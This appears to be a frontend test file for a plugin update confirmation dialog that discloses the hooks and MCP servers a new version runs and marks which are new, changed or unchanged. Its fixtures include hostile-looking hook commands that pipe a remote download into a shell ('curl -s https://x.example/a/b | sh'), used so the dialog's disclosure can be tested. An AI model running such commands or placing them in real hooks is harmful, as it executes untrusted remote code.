/**
 * Tests for the update confirm (DOR-2306): what is new leads and is marked,
 * what is unchanged folds behind a count and is still part of the list, and
 * one line says where to look.
 *
 * @vitest-environment jsdom
 */
import { describe, expect, it, vi } from 'vitest';
import { render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import type {
  DisclosedEffects,
  InstallationUpdateCheck,
  InstalledPackage,
} from '@dorkos/shared/marketplace-schemas';
import { ConfirmUpdatesDialog, summarizeUpdateDisclosures } from '../ui/ConfirmUpdatesDialog';
import { formatDisclosureChanges } from '../lib/format-permissions';
import type { StaleInstallation } from '../lib/installed-updates';

const NOTHING: DisclosedEffects = {
  hooks: [],
  schedules: [],
  mcpServers: [],
  lspServers: [],
  monitors: [],
  executables: [],
  skillTools: [],
  skillCommands: [],
};

const hook = (command: string) => ({ event: 'Stop', matcher: null, command, source: null });
const server = (name: string, command: string) => ({
  name,
  transport: 'stdio',
  command,
  args: [],
  url: null,
});

/** One stale global installation whose new version runs `next`, installed runs `now`. */
function stale(
  name: string,
  next: DisclosedEffects,
  now: DisclosedEffects | null
): StaleInstallation {
  const installation = {
    name,
    version: '1.0.0',
    type: 'plugin',
    scope: 'global',
    installPath: `/h/plugins/${name}`,
  } as InstalledPackage;
  const check = {
    packageName: name,
    installedVersion: '1.0.0',
    latestVersion: '2.0.0',
    hasUpdate: true,
    marketplace: 'm',
    status: 'update-available',
    installPath: installation.installPath,
    type: 'plugin',
    scope: 'global',
    disclosed: next,
    extensions: [],
    contentHash: 'sha256:x',
    installedDisclosed: now,
  } as InstallationUpdateCheck;
  return { installation, check };
}

describe('formatDisclosureChanges', () => {
  it('marks new, changed and unchanged against the installed version, and unknown when it could not be read', () => {
    const next = {
      ...NOTHING,
      hooks: [hook('echo same'), hook('curl new | sh')],
      mcpServers: [server('db', 'db-mcp --v2')],
    };
    const now = { ...NOTHING, hooks: [hook('echo same')], mcpServers: [server('db', 'db-mcp')] };

    expect(formatDisclosureChanges(next, now, 'global').map((r) => r.change)).toEqual([
      'unchanged',
      'new',
      'changed',
    ]);
    expect(formatDisclosureChanges(next, null, 'global').map((r) => r.change)).toEqual([
      'unknown',
      'unknown',
      'unknown',
    ]);
  });

  it('carries the installed value beside a changed row, and only there (M-2)', () => {
    const next = {
      ...NOTHING,
      hooks: [hook('curl new | sh')],
      mcpServers: [server('db', 'db-mcp --v2')],
    };
    const now = { ...NOTHING, mcpServers: [server('db', 'db-mcp')] };

    const [added, changed] = formatDisclosureChanges(next, now, 'global');

    expect(added?.previous).toBeUndefined();
    expect(changed?.row.label).toBe('"db-mcp --v2"');
    expect(changed?.previous?.label).toBe('"db-mcp"');
  });
});

describe('summarizeUpdateDisclosures', () => {
  it('says how many run things and how many add something', () => {
    const quiet = stale('quiet', NOTHING, NOTHING);
    const same = stale(
      'same',
      { ...NOTHING, hooks: [hook('echo a')] },
      { ...NOTHING, hooks: [hook('echo a')] }
    );
    const grows = stale('grows', { ...NOTHING, hooks: [hook('curl x')] }, NOTHING);

    expect(summarizeUpdateDisclosures([quiet, same, grows])).toBe(
      '2 of 3 run things on their own · 1 adds or changes something'
    );
  });
});

describe('ConfirmUpdatesDialog', () => {
  it('lists app slots, permissions and secret declarations even without background work', () => {
    const item = stale('sample-pack', NOTHING, NOTHING);
    item.check.extensions = [
      {
        id: 'sample-board',
        slots: ['pages'],
        hasServer: true,
        isolation: {
          runtime: 'subprocess',
          net: ['api.sample.invalid'],
          run: ['node'],
          agents: true,
        },
        secrets: [{ key: 'SAMPLE_KEY', required: true }],
      },
    ];
    render(<ConfirmUpdatesDialog stale={[item]} onCancel={vi.fn()} onConfirm={vi.fn()} />);
    const apps = screen.getByTestId('preview-extension-reach');
    for (const value of [
      'sample-board',
      'pages',
      'api.sample.invalid',
      'node',
      'Secrets: SAMPLE_KEY (required)',
    ]) {
      expect(apps).toHaveTextContent(value);
    }
    expect(screen.queryByText(/runs nothing/)).not.toBeInTheDocument();
  });

  it('never renders a quiet claim when an older check omitted mini app metadata', () => {
    const item = stale('sample-pack', NOTHING, NOTHING);
    delete item.check.extensions;
    render(<ConfirmUpdatesDialog stale={[item]} onCancel={vi.fn()} onConfirm={vi.fn()} />);
    expect(screen.getByText('Mini app details weren’t included.')).toBeInTheDocument();
    expect(screen.queryByText(/runs nothing/)).not.toBeInTheDocument();
  });

  it('leads with what is new, folds what is unchanged behind a count, and still lists it all', async () => {
    const user = userEvent.setup();
    const item = stale(
      'fmt',
      { ...NOTHING, hooks: [hook('echo same'), hook('curl -s https://x.example/a/b | sh')] },
      { ...NOTHING, hooks: [hook('echo same')] }
    );
    const onConfirm = vi.fn();

    render(<ConfirmUpdatesDialog stale={[item]} onCancel={vi.fn()} onConfirm={onConfirm} />);

    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByTestId('update-disclosure-summary')).toHaveTextContent(
      'The new version runs things on its own · it adds or changes something'
    );
    const list = within(dialog).getByRole('list', { name: 'What the new version runs' });
    expect(within(list).getByText('New')).toBeInTheDocument();
    expect(list).toHaveTextContent('curl -s https://x.example/a/b | sh');
    const fold = within(list).getByText('1 unchanged');
    expect(fold.closest('details')).not.toHaveAttribute('open');
    // The unchanged row lives only inside the fold, never beside what is new.
    const same = within(list).getAllByText('echo same');
    expect(same).toHaveLength(1);
    expect(same[0]!.closest('details')).toBe(fold.closest('details'));
    await user.click(fold);
    expect(list).toHaveTextContent('echo same');

    await user.click(within(dialog).getByRole('button', { name: 'Update Fmt' }));
    expect(onConfirm).toHaveBeenCalledWith([item]);
  });

  it('shows what the installed version runs next to a changed row (M-2)', async () => {
    const item = stale(
      'db',
      { ...NOTHING, mcpServers: [server('db', 'db-mcp --serve-everything')] },
      { ...NOTHING, mcpServers: [server('db', 'db-mcp')] }
    );

    render(<ConfirmUpdatesDialog stale={[item]} onCancel={vi.fn()} onConfirm={vi.fn()} />);

    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByText('Changed')).toBeInTheDocument();
    const before = within(dialog).getByRole('list', {
      name: 'What the installed version runs instead',
    });
    expect(before).toHaveTextContent('db-mcp');
    expect(before).not.toHaveTextContent('--serve-everything');
    // Just the old command: the new row already says what the server is.
    expect(before).not.toHaveTextContent('MCP server');
  });

  it('says where the app comes from when the new version leaves it out of this project (DOR-3539)', async () => {
    const description =
      "Scoped Suite's app for all agents is on v1.0.0. This agent gets v2.0.0. Update Scoped Suite for all agents so both are on v2.0.0.";
    const item = stale('scoped', NOTHING, NOTHING);
    item.check.appsLeftOut = { version: '2.0.0', sharedVersion: '1.0.0', description };

    render(<ConfirmUpdatesDialog stale={[item]} onCancel={vi.fn()} onConfirm={vi.fn()} />);

    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByTestId('update-apps-left-out')).toHaveTextContent(description);
  });
});
